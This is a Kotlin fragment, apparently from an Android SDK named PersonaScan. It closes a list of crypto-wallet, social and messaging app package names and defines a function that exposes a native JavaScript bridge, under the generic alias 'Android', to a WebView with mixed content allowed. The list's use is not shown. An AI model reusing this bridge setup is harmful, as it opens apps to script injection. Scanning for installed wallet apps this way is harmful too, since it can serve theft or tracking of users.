        "piuk.blockchain.android",
        "com.ledger.live",
        "io.rainbow",
        "me.proton.wallet.android",
        "com.okinc.okex.pro",
        "com.bybit.app",
        "com.ktx.global",
        "com.uniswap.mobile",
        "com.android.chrome",
        "com.facebook.katana",
        "com.instagram.android",
        "com.zhiliaoapp.musically",
        "com.twitter.android",
        "com.whatsapp",
        "org.telegram.messenger",
        "com.discord",
        "com.snapchat.android",
        "com.google.android.gm",
        "com.android.vending",
      )

    @JvmStatic
    fun attach(
      webView: WebView,
      context: Context,
      bridge: PersonaScanBridge = PersonaScanBridge(context),
    ): PersonaScanBridge {
      val settings = webView.settings
      settings.javaScriptEnabled = true
      settings.domStorageEnabled = true
      settings.databaseEnabled = true
      settings.mediaPlaybackRequiresUserGesture = false
      if (Build.VERSION.SDK_INT >= 21) {
        settings.mixedContentMode = android.webkit.WebSettings.MIXED_CONTENT_COMPATIBILITY_MODE
      }
      if (context is Activity) {
        bridge.bindActivity(context)
      }
      webView.addJavascriptInterface(bridge, "PersonaScanAndroid")
      // Alias some hosts already use.
      webView.addJavascriptInterface(bridge, "Android")
      return bridge
    }
  }
}
